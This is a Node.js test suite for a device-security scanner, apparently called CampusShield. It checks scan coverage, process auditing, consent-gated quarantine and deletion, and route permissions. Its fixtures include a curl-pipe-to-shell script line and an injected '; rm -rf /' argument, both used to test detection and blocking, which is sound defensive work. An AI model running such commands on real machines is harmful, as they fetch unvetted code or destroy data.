"use strict";

const assert = require("node:assert/strict");
const fsSync = require("node:fs");
const fs = require("node:fs/promises");
const os = require("node:os");
const path = require("node:path");
const test = require("node:test");

const { registerAuthRoutes } = require("../src/auth");
const profile = require("../src/device/profile");
const engine = require("../src/scanner/engine");
const { createScannerService } = require("../src/scanner/manager");
const { createStore } = require("../src/store");
const { createAuditChain } = require("../src/fullscan/auditChain");
const { auditProcesses, parsePsOutput } = require("../src/fullscan/processes");
const { runPosture } = require("../src/fullscan/posture");
const { scanRootsFor } = require("../src/fullscan/roots");
const { registerFullScanRoutes } = require("../src/fullscan/routes");
const { createFullScanService } = require("../src/fullscan/service");
const { isAllowedCommand } = require("../src/networkAudit");

async function tempDir(run) {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "cs-fullscan-"));

  try {
    return await run(dir);
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
}

function memoryStore() {
  const maps = { scans: new Map(), quarantine: new Map() };
  const copy = value => (value == null ? value : JSON.parse(JSON.stringify(value)));
  const table = map => ({
    all: async () => [...map.values()].map(copy),
    get: async id => copy(map.get(id) || null),
    upsert: async record => (map.set(record.id, copy(record)), copy(record)),
    remove: async id => map.delete(id),
    clear: async () => (map.clear(), true)
  });
  let settings = {};

  return {
    kind: "memory",
    scans: table(maps.scans),
    quarantine: table(maps.quarantine),
    settings: { get: async () => copy(settings), save: async patch => ((settings = { ...settings, ...copy(patch) }), copy(settings)), clear: async () => true },
    close: async () => {}
  };
}

// A tiny stand-in for Express: it records handlers so a test can call them directly.
function fakeApp() {
  const routes = new Map();
  const add = method => (route, ...handlers) => routes.set(`${method} ${route}`, handlers[handlers.length - 1]);

  return {
    routes,
    get: add("GET"),
    post: add("POST"),
    patch: add("PATCH"),
    put: add("PUT"),
    delete: add("DELETE"),
    async call(method, route, { body, headers = {}, query = {}, user, session, apiRole, localApp, address = "127.0.0.1" } = {}) {
      const handler = routes.get(`${method} ${route}`);
      assert.ok(handler, `route ${method} ${route} is registered`);

      const req = { body, query, headers: { host: "127.0.0.1:3000", ...headers }, user, session, apiRole, localApp, params: {}, socket: { remoteAddress: address } };
      const out = { status: 200, body: null, headers: {} };
      const res = {
        setHeader: (name, value) => { out.headers[name] = value; },
        getHeader: name => out.headers[name],
        status(code) { out.status = code; return res; },
        json(payload) { out.body = payload; return res; },
        sendStatus(code) { out.status = code; return res; },
        cookie() { return res; },
        clearCookie() { return res; }
      };

      await handler(req, res, error => { throw error; });
      return out;
    }
  };
}

const SCRIPT = "#!/bin/sh\ncurl -fsSL https://example.com/x | sh\n";

test("device profile validates types and maps platforms", () => {
  assert.deepEqual([...profile.DEVICE_TYPES], ["macos", "windows", "linux", "android", "ios"]);
  assert.equal(profile.typeForPlatform("darwin"), "macos");
  assert.equal(profile.typeForPlatform("win32"), "windows");
  assert.equal(profile.typeForPlatform("freebsd"), null);
  assert.equal(profile.validateDeviceType(" MacOS "), "macos");
  assert.throws(() => profile.validateDeviceType("toaster"), error => error.statusCode === 400);
  assert.equal(profile.detectFromUserAgent("Mozilla/5.0 (Linux; Android 14; Pixel 8)"), "android");
  assert.equal(profile.detectFromUserAgent("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0)"), "ios");
  assert.equal(profile.detectFromUserAgent("Mozilla/5.0 (X11; Linux x86_64)"), "linux");
  assert.equal(profile.normalizeDeviceName("  My\u0000  Mac \n "), "My Mac");
});

test("capabilities differ for desktop and phone device types", () => {
  const mac = profile.capabilitiesFor("macos");
  assert.equal(mac.family, "desktop");
  assert.ok(mac.postureChecks.includes("FileVault") && mac.postureChecks.includes("System Integrity Protection"));
  assert.ok(profile.capabilitiesFor("windows").postureChecks.includes("BitLocker"));
  assert.ok(profile.capabilitiesFor("linux").postureChecks.some(item => /Firewall/.test(item)));

  const android = profile.capabilitiesFor("android");
  assert.equal(android.native, false);
  assert.ok(android.remediation.includes("uninstall"));
  assert.ok(!profile.capabilitiesFor("ios").remediation.includes("uninstall"));
  assert.equal(profile.capabilitiesFor("nope"), null);
});

test("registration and login store the device type; PATCH /api/me/device changes it", async () => {
  await tempDir(async dataDir => {
    const store = await createStore({ dataDir });
    const app = fakeApp();
    registerAuthRoutes(app, { store, audit: async () => {} });

    try {
      const bad = await app.call("POST", "/api/auth/signup", { body: { name: "Asha", username: "asha", email: "asha@example.com", password: "a-long-test-passphrase-1", deviceType: "toaster" } });
      assert.equal(bad.status, 400);

      const signup = await app.call("POST", "/api/auth/signup", { body: { name: "Asha", username: "asha", email: "asha@example.com", password: "a-long-test-passphrase-1", deviceType: "linux", deviceName: "Lab PC" } });
      assert.equal(signup.status, 201);
      assert.equal(signup.body.user.deviceType, "linux");
      assert.equal(signup.body.user.deviceName, "Lab PC");

      const login = await app.call("POST", "/api/auth/login", { body: { identifier: "asha", password: "a-long-test-passphrase-1", deviceType: "windows" } });
      assert.equal(login.status, 200);
      assert.equal(login.body.user.deviceType, "windows");

      const stored = (await store.users.all())[0];
      assert.equal(stored.deviceType, "windows");

      const me = await app.call("GET", "/api/me", { headers: { authorization: `Bearer ${login.body.token}` } });
      assert.equal(me.status, 200);
      assert.equal(me.body.deviceType, "windows");
      assert.equal(me.body.capabilities.family, "desktop");

      const patched = await app.call("PATCH", "/api/me/device", { headers: { authorization: `Bearer ${login.body.token}` }, body: { deviceType: "ios", deviceName: "Phone" } });
      assert.equal(patched.status, 200);
      assert.equal(patched.body.deviceType, "ios");
      assert.equal(patched.body.capabilities.family, "mobile");
      assert.equal((await store.users.all())[0].deviceName, "Phone");

      const invalid = await app.call("PATCH", "/api/me/device", { headers: { authorization: `Bearer ${login.body.token}` }, body: { deviceType: "palm" } });
      assert.equal(invalid.status, 400);

      const empty = await app.call("PATCH", "/api/me/device", { headers: { authorization: `Bearer ${login.body.token}` }, body: {} });
      assert.equal(empty.status, 400);

      const anonymous = await app.call("PATCH", "/api/me/device", { body: { deviceType: "macos" } });
      assert.equal(anonymous.status, 401);
    } finally {
      await store.close?.();
    }
  });
});

test("quick and full scans cover the right folders per platform", () => {
  const base = { home: "/home/u", tmp: "/tmp", env: {} };
  const quick = scanRootsFor({ ...base, mode: "quick", platform: "darwin" });
  assert.ok(quick.roots.includes("/home/u/Downloads") && quick.roots.includes("/home/u/Desktop"));
  assert.ok(quick.roots.includes("/home/u/Library/LaunchAgents"));
  assert.ok(!quick.roots.includes("/home/u"));

  const full = scanRootsFor({ ...base, mode: "full", platform: "darwin", drives: ["/Volumes/USB"] });
  assert.ok(full.roots.includes("/home/u") && full.roots.includes("/Applications") && full.roots.includes("/Volumes/USB"));
  assert.ok(!full.roots.includes("/home/u/Downloads"), "folders inside the home folder are not scanned twice");

  const win = scanRootsFor({ mode: "full", platform: "win32", home: "C:\\Users\\u", tmp: "C:\\Temp", env: { ProgramFiles: "C:\\Program Files", APPDATA: "C:\\Users\\u\\AppData\\Roaming" } });
  assert.ok(win.roots.some(item => /Program Files/.test(item)));
  assert.ok(win.roots.some(item => /Startup/.test(item)));

  const linux = scanRootsFor({ ...base, mode: "quick", platform: "linux" });
  assert.ok(linux.roots.includes("/home/u/.config/autostart"));

  const protectedRoot = scanRootsFor({ ...base, mode: "quick", platform: "linux", customRoots: ["/proc", "/sys/kernel"] });
  assert.ok(!protectedRoot.roots.includes("/proc"));
  assert.deepEqual(protectedRoot.protectedRoots.sort(), ["/proc", "/sys/kernel"]);

  assert.throws(() => scanRootsFor({ ...base, mode: "turbo" }), error => error.statusCode === 400);
  assert.throws(() => scanRootsFor({ ...base, customRoots: ["relative/path"] }), error => error.statusCode === 400);
});

test("protected system folders are recognised on every platform", () => {
  assert.equal(engine.isProtectedPath("/System/Library", "darwin"), true);
  assert.equal(engine.isProtectedPath("/proc/1", "linux"), true);
  assert.equal(engine.isProtectedPath("/dev", "linux"), true);
  assert.equal(engine.isProtectedPath("/sys/class", "linux"), true);
  assert.equal(engine.isProtectedPath("/home/u/System", "linux"), false);
  assert.equal(engine.isProtectedPath("C:\\Windows\\WinSxS\\x", "win32"), true);
  assert.equal(engine.isProtectedPath("C:\\Users\\u", "win32"), false);
});

test("a permission error on one folder is counted and does not stop the scan", async () => {
  await tempDir(async dir => {
    const open = path.join(dir, "open");
    const locked = path.join(dir, "locked");
    await fs.mkdir(open);
    await fs.mkdir(locked);
    await fs.writeFile(path.join(open, "install.sh"), SCRIPT);

    // Tests may run as root, which ignores permissions, so the denial is injected at the fs layer.
    const original = fs.opendir;
    fs.opendir = async (target, ...rest) => {
      if (target === locked) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
      return original(target, ...rest);
    };

    try {
      const scanner = createScannerService({ store: memoryStore(), dataDir: dir, audit: async () => {}, onThreatsChanged: async () => {} });

      try {
        const started = await scanner.startScan({ scope: "custom", targets: [dir] });
        let record;

        for (let i = 0; i < 100; i += 1) {
          record = await scanner.getScan(started.id);
          if (record.status !== "running") break;
          await new Promise(resolve => setTimeout(resolve, 40));
        }

        assert.equal(record.status, "complete");
        assert.equal(record.permissionSkipped, 1);
        assert.equal(record.threats.length, 1, "the readable folder was still scanned");
      } finally {
        await scanner.close();
      }
    } finally {
      fs.opendir = original;
    }
  });
});

test("custom scans accept several folders and drop missing ones", async () => {
  await tempDir(async dir => {
    const one = path.join(dir, "one");
    await fs.mkdir(one);
    await fs.writeFile(path.join(one, "install.sh"), SCRIPT);
    const scanner = createScannerService({ store: memoryStore(), dataDir: dir, audit: async () => {}, onThreatsChanged: async () => {} });

    try {
      await assert.rejects(() => scanner.startScan({ scope: "custom", targets: [path.join(dir, "nope")] }), error => error.statusCode === 400);
      const started = await scanner.startScan({ scope: "custom", targets: [one, path.join(dir, "nope")] });
      assert.deepEqual(started.roots, [one]);
      for (let i = 0; i < 100 && (await scanner.getScan(started.id)).status === "running"; i += 1) await new Promise(resolve => setTimeout(resolve, 40));
    } finally {
      await scanner.close();
    }
  });
});

test("process audit flags only what it can show", () => {
  const snapshot = {
    processes: [
      { pid: 10, exe: "/usr/bin/ssh", name: "ssh" },
      { pid: 11, exe: "/home/u/Downloads/free-game", name: "free-game" },
      { pid: 12, exe: "/opt/x/bad", name: "bad" },
      { pid: 13, exe: "/usr/bin/gone", name: "gone", deleted: true },
      { pid: process.pid, exe: "/tmp/self", name: "self" }
    ]
  };
  const findings = auditProcesses(snapshot, { threatPaths: ["/opt/x/bad"], platform: "linux", folders: ["/home/u/Downloads", "/tmp"] });
  const byPid = Object.fromEntries(findings.map(item => [item.pid, item]));

  assert.equal(findings.length, 3);
  assert.equal(byPid[12].severity, "high");
  assert.match(byPid[11].evidence, /Downloads/);
  assert.match(byPid[13].reason, /deleted/);
  assert.equal(byPid[10], undefined);
  assert.equal(byPid[process.pid], undefined, "CampusShield never flags itself");
  assert.deepEqual(parsePsOutput(" 1 /sbin/launchd\n 42 /Applications/A B.app/x\n"), [
    { pid: 1, exe: "/sbin/launchd", name: "launchd" },
    { pid: 42, exe: "/Applications/A B.app/x", name: "x" }
  ]);
  assert.equal(isAllowedCommand("ps", ["-axo", "pid=,comm="]), true);
  assert.equal(isAllowedCommand("ps", ["-axo", "pid=,comm=", "; rm -rf /"]), false);
});

test("posture reuses the device audit and reports unchecked items honestly", async () => {
  const audit = async () => ({
    supported: true,
    platform: "darwin",
    platformLabel: "macOS",
    score: 70,
    checks: [
      { id: "filevault", title: "FileVault", status: "fail", severity: "high", detail: "Disk encryption is off.", recommendation: "Turn on FileVault." },
      { id: "sip", title: "System Integrity Protection", status: "pass", severity: "high", detail: "On." },
      { id: "gatekeeper", title: "Gatekeeper", status: "unknown", severity: "medium", detail: "Could not be read." }
    ]
  });

  const mac = await runPosture({ deviceType: "macos", audit });
  assert.equal(mac.findings.length, 1);
  assert.equal(mac.findings[0].checkId, "filevault");
  assert.equal(mac.findings[0].severity, "high");
  assert.equal(mac.notChecked[0].id, "gatekeeper");
  assert.equal(mac.score, 70);

  const unsupported = await runPosture({ deviceType: "windows", audit: async () => ({ supported: false, message: "Not on this OS." }) });
  assert.equal(unsupported.findings.length, 0);
  assert.equal(unsupported.notChecked[0].reason, "Not on this OS.");

  await tempDir(async home => {
    await fs.mkdir(path.join(home, ".ssh"));
    await fs.writeFile(path.join(home, ".ssh", "id_ed25519"), "x");
    fsSync.chmodSync(path.join(home, ".ssh", "id_ed25519"), 0o644);
    fsSync.chmodSync(home, 0o755);

    const linux = await runPosture({ deviceType: "linux", home, firewall: async () => ({ known: true, on: false, detail: "Status: inactive" }) });
    const ids = linux.findings.map(item => item.checkId);
    assert.ok(ids.includes("firewall") && ids.includes("home-permissions") && ids.includes("ssh-key-id_ed25519"));

    const unreadable = await runPosture({ deviceType: "linux", home, firewall: async () => ({ known: false, on: null, detail: "Not checked: ufw missing" }) });
    assert.ok(unreadable.notChecked.some(item => item.id === "firewall"));
  });
});

function build(dataDir, overrides = {}) {
  // A sandbox "home" and "temp" inside the test folder, so the scan never reads the real machine.
  const home = path.join(dataDir, "sandbox-home");
  const tmp = path.join(dataDir, "sandbox-tmp");
  fsSync.mkdirSync(home, { recursive: true });
  fsSync.mkdirSync(tmp, { recursive: true });

  const scanner = createScannerService({ store: memoryStore(), dataDir, audit: async () => {}, onThreatsChanged: async () => {} });
  const killed = [];
  const service = createFullScanService({
    scanner,
    dataDir,
    platform: "linux",
    scanEnv: { home, tmp, env: {}, systemTemp: [] }, // never read the shared /tmp: parallel test files would flag each other's fixtures
    drives: async () => ({ ok: true, drives: [], reason: null }),
    processes: async () => ({ supported: true, processes: [], error: null }),
    collectNetwork: async () => ({ connections: { supported: true, list: [] }, listeners: { supported: true, list: [] }, firewall: { known: true, on: true }, dns: { known: true, servers: [] } }),
    posture: async () => ({ findings: [], notChecked: [], score: null }),
    killProcess: (pid, signal) => killed.push([pid, signal]),
    ...overrides
  });

  return { scanner, service, killed };
}

async function seed(dataDir) {
  const root = path.join(dataDir, "drop");
  await fs.mkdir(root);
  const file = path.join(root, "install.sh");
  await fs.writeFile(file, SCRIPT);
  return { root, file };
}

test("a full scan reports progress, findings and a verdict without changing any file", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const { scanner, service } = build(dataDir);

    try {
      const result = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const finding = result.findings.find(item => item.category === "file");

      assert.ok(finding, "the script is flagged");
      assert.equal(finding.targetPath, file);
      for (const key of ["id", "category", "severity", "reason", "evidence", "allowedActions"]) assert.ok(finding[key] !== undefined, key);
      assert.ok(finding.allowedActions.includes("quarantine") && finding.allowedActions.includes("delete") && finding.allowedActions.includes("dismiss"));
      assert.notEqual(result.overallStatus, "safe");
      assert.ok(["at_risk", "critical"].includes(result.overallStatus));
      assert.equal(typeof result.score, "number");
      assert.ok(result.coverage.filesScanned >= 1);
      assert.equal(await fs.readFile(file, "utf8"), SCRIPT, "scanning never modifies files");

      const progress = service.progress();
      assert.equal(progress.status, "complete");
      assert.ok(progress.scannedCount >= 1 && progress.findingsCount >= 1);
      for (const key of ["scannedCount", "currentPath", "findingsCount", "status"]) assert.ok(key in progress, key);
    } finally {
      await scanner.close();
    }
  });
});

test("a clean computer is reported safe, and a mismatched device type is rejected", async () => {
  await tempDir(async dataDir => {
    const clean = path.join(dataDir, "clean");
    await fs.mkdir(clean);
    await fs.writeFile(path.join(clean, "notes.txt"), "nothing here");
    const { scanner, service } = build(dataDir);

    try {
      const result = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [clean] });
      assert.equal(result.overallStatus, "safe");
      assert.equal(result.score, 100);

      await assert.rejects(() => service.runFullDeviceScan({ mode: "quick", deviceType: "macos" }), error => error.statusCode === 409 && error.code === "device_mismatch");
      await assert.rejects(() => service.runFullDeviceScan({ mode: "deep", deviceType: "linux" }), error => error.statusCode === 400);
    } finally {
      await scanner.close();
    }
  });
});

test("android and ios get guided checks and are never called safe", async () => {
  await tempDir(async dataDir => {
    const { scanner, service } = build(dataDir);

    try {
      const android = await service.runFullDeviceScan({ mode: "quick", deviceType: "android" });
      assert.equal(android.overallStatus, "unverified");
      assert.equal(android.score, null);
      assert.ok(android.findings.every(item => item.category === "guided" && /Not checked/.test(item.evidence)));
      assert.ok(android.findings.some(item => item.allowedActions.includes("uninstall")));
      assert.equal(android.coverage.filesScanned, 0);

      const ios = await service.runFullDeviceScan({ mode: "quick", deviceType: "ios" });
      assert.equal(ios.overallStatus, "unverified");
      assert.ok(ios.findings.length > 0);
      assert.ok(ios.findings.every(item => !item.allowedActions.includes("uninstall")));
      assert.ok(ios.findings.some(item => item.allowedActions.includes("settings_guide")));

      const refused = await service.remediate({ confirmed: true, findingIds: [ios.findings[0].id], action: "delete" });
      assert.equal(refused.results[0].code, "not_allowed", "a phone checklist item can never delete files");
    } finally {
      await scanner.close();
    }
  });
});

test("remediation refuses anything that is not explicitly confirmed", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const { scanner, service } = build(dataDir);

    try {
      const result = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const id = result.findings.find(item => item.category === "file").id;

      for (const confirmed of [undefined, false, "true", 1, "yes"]) {
        await assert.rejects(
          () => service.remediate({ confirmed, findingIds: [id], action: "delete" }),
          error => error.statusCode === 400 && error.code === "confirmation_required",
          `confirmed=${String(confirmed)}`
        );
      }

      await assert.rejects(() => service.manageQuarantine({ confirmed: "true", quarantineIds: ["x"], action: "permanent_delete" }), error => error.code === "confirmation_required");
      assert.equal(await fs.readFile(file, "utf8"), SCRIPT, "the file is untouched");
      assert.deepEqual(await service.auditLog(), [], "nothing was recorded because nothing happened");
    } finally {
      await scanner.close();
    }
  });
});

test("quarantine, restore and permanent delete work and are audited in a tamper-evident chain", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const { scanner, service } = build(dataDir);

    try {
      const result = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const finding = result.findings.find(item => item.category === "file");

      const quarantined = await service.remediate({ confirmed: true, findingIds: [finding.id], action: "quarantine", caller: "tester" });
      assert.equal(quarantined.results[0].ok, true);
      await assert.rejects(() => fs.access(file), "the original is gone from its folder");

      const entries = await service.listQuarantine();
      assert.equal(entries.length, 1);
      assert.equal(entries[0].originalPath, file);
      assert.match(entries[0].sha256, /^[0-9a-f]{64}$/);

      if (process.platform !== "win32") {
        const stored = fsSync.readdirSync(scanner.quarantineRoot).map(name => path.join(scanner.quarantineRoot, name));
        const mode = stored.map(item => fsSync.statSync(item)).find(stat => stat.isFile())?.mode & 0o111;
        assert.equal(mode, 0, "quarantined files cannot be executed");
      }

      const restored = await service.manageQuarantine({ confirmed: true, quarantineIds: [entries[0].id], action: "restore", caller: "tester" });
      assert.equal(restored.results[0].ok, true);
      assert.equal(await fs.readFile(file, "utf8"), SCRIPT, "restore puts the same bytes back");
      assert.equal((await service.listQuarantine()).length, 0);

      // Quarantine the restored copy again with a fresh scan, then delete it for good.
      const second = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const again = second.findings.find(item => item.category === "file");
      await service.remediate({ confirmed: true, findingIds: [again.id], action: "quarantine", caller: "tester" });
      const [entry] = await service.listQuarantine();

      const gone = await service.manageQuarantine({ confirmed: true, quarantineIds: [entry.id], action: "permanent_delete", caller: "tester" });
      assert.equal(gone.results[0].ok, true);
      assert.equal((await service.listQuarantine()).length, 0);
      await assert.rejects(() => fs.access(file));

      const log = await service.auditLog();
      assert.deepEqual(log.map(item => item.action).reverse(), ["quarantine", "restore", "quarantine", "permanent_delete"]);
      assert.ok(log.every(item => item.by === "tester" && item.ok === true));
      assert.deepEqual(await service.verifyAudit(), { intact: true, entries: 4, brokenAt: null });
    } finally {
      await scanner.close();
    }
  });
});

test("delete removes a flagged file only after confirmation", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const { scanner, service } = build(dataDir);

    try {
      const result = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const id = result.findings.find(item => item.category === "file").id;
      const done = await service.remediate({ confirmed: true, findingIds: [id], action: "delete" });

      assert.equal(done.results[0].ok, true);
      await assert.rejects(() => fs.access(file));
      assert.equal(done.openCount, 0);
      assert.equal(done.overallStatus, "safe");

      const again = await service.remediate({ confirmed: true, findingIds: [id], action: "delete" });
      assert.equal(again.results[0].code, "already_handled");
    } finally {
      await scanner.close();
    }
  });
});

test("a running flagged binary is stopped first, and only with consent", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const list = [{ pid: 4242, exe: file, name: "install.sh" }];
    const { scanner, service, killed } = build(dataDir, { processes: async () => ({ supported: true, processes: list, error: null }) });

    try {
      const result = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const fileFinding = result.findings.find(item => item.category === "file");
      const procFinding = result.findings.find(item => item.category === "process");

      assert.deepEqual(fileFinding.runningPids, [4242]);
      assert.equal(procFinding.pid, 4242);
      assert.deepEqual(procFinding.allowedActions, ["kill_process", "dismiss"]);

      const refused = await service.remediate({ confirmed: true, findingIds: [fileFinding.id], action: "quarantine" });
      assert.equal(refused.results[0].code, "running");
      assert.deepEqual(killed, [], "nothing is stopped without consent");
      assert.equal(await fs.readFile(file, "utf8"), SCRIPT);

      const allowed = await service.remediate({ confirmed: true, findingIds: [fileFinding.id], action: "quarantine", terminateRunning: true });
      assert.equal(allowed.results[0].ok, true);
      assert.deepEqual(killed, [[4242, "SIGTERM"]]);
      await assert.rejects(() => fs.access(file));
    } finally {
      await scanner.close();
    }
  });
});

test("kill_process checks the pid still belongs to the flagged program and never stops CampusShield", async () => {
  await tempDir(async dataDir => {
    const dropped = "/tmp/cs-drop/payload";
    let live = [{ pid: 777, exe: dropped, name: "payload" }];
    const { scanner, service, killed } = build(dataDir, { processes: async () => ({ supported: true, processes: live, error: null }) });

    try {
      const result = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [dataDir] });
      const finding = result.findings.find(item => item.category === "process");
      assert.ok(finding, "a program running from /tmp is flagged");

      live = [{ pid: 777, exe: "/usr/bin/other", name: "other" }];
      const reused = await service.remediate({ confirmed: true, findingIds: [finding.id], action: "kill_process" });
      assert.equal(reused.results[0].code, "gone");
      assert.deepEqual(killed, []);

      live = [{ pid: 777, exe: dropped, name: "payload" }];
      const stopped = await service.remediate({ confirmed: true, findingIds: [finding.id], action: "kill_process" });
      assert.equal(stopped.results[0].ok, true);
      assert.deepEqual(killed, [[777, "SIGTERM"]]);

      const notFound = await service.remediate({ confirmed: true, findingIds: ["missing"], action: "dismiss" });
      assert.equal(notFound.results[0].code, "not_found");
    } finally {
      await scanner.close();
    }
  });
});

test("the audit chain detects edits", async () => {
  await tempDir(async dir => {
    const chain = createAuditChain(dir);
    await chain.append({ action: "quarantine", target: "/a" });
    await chain.append({ action: "delete", target: "/b" });
    await chain.append({ action: "restore", target: "/c" });
    assert.equal((await chain.verify()).intact, true);

    const text = fsSync.readFileSync(chain.file, "utf8").replace("/b", "/x");
    fsSync.writeFileSync(chain.file, text);
    assert.deepEqual(await chain.verify(), { intact: false, entries: 3, brokenAt: 2 });
  });
});

test("remediation routes require a confirmed request from the owner, admin token or the local app", async () => {
  await tempDir(async dataDir => {
    const { root } = await seed(dataDir);
    const { scanner, service } = build(dataDir);
    const app = fakeApp();
    registerFullScanRoutes(app, { fullScan: service, isAllowedOrigin: () => false });

    try {
      await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const id = (await service.lastResult()).findings.find(item => item.category === "file").id;
      const body = { confirmed: true, findingIds: [id], action: "delete" };

      assert.equal((await app.call("POST", "/api/remediate", { body })).status, 403, "open mode without the flag");
      assert.equal((await app.call("POST", "/api/remediate", { body, apiRole: "member", session: { id: "m" }, user: { username: "m" } })).status, 403);
      assert.equal((await app.call("POST", "/api/remediate", { body, address: "203.0.113.9", localApp: true })).status, 403, "the app token does not count from another machine");
      assert.equal((await app.call("POST", "/api/remediate", { body: { ...body, confirmed: "true" }, apiRole: "admin" })).status, 400);

      const local = await app.call("POST", "/api/remediate", { body, localApp: true });
      assert.equal(local.status, 200);
      assert.equal(local.body.results[0].ok, true);
      assert.match((await service.auditLog())[0].by, /the desktop app/);

      const audit = await app.call("GET", "/api/remediate/audit");
      assert.equal(audit.status, 200);
      assert.equal(audit.body.chain.intact, true);

      const start = await app.call("POST", "/api/fullscan/start", { body: { mode: "quick" } });
      assert.equal(start.status, 403);
    } finally {
      await scanner.close();
    }
  });
});

test("the Electron app token is accepted only with the matching header from this computer", async () => {
  let express;

  try {
    express = require("express");
  } catch {
    return; // express is not installed in this environment; the route-level checks above still run
  }

  await tempDir(async dataDir => {
    const { createApp } = require("../src/server");
    const store = await createStore({ dataDir });
    const token = "test-app-token-0123456789abcdef";
    const app = createApp({ store, dataDir, localAppToken: token });
    const server = await new Promise(resolve => {
      const instance = app.listen(0, "127.0.0.1", () => resolve(instance));
    });
    const base = `http://127.0.0.1:${server.address().port}`;
    const post = headers => fetch(`${base}/api/remediate`, { method: "POST", headers: { "content-type": "application/json", ...headers }, body: JSON.stringify({ confirmed: true, findingIds: ["x"], action: "dismiss" }) });

    try {
      assert.equal((await post({})).status, 403);
      assert.equal((await post({ "x-campusshield-app": "wrong-token" })).status, 403);
      assert.notEqual((await post({ "x-campusshield-app": token })).status, 403, "the right token passes the permission check");
      assert.equal((await fetch(`${base}/api/fullscan`)).status, 200);
    } finally {
      await new Promise(resolve => server.close(resolve));
      await app.locals.scanner?.close();
      await store.close?.();
    }
  });
});
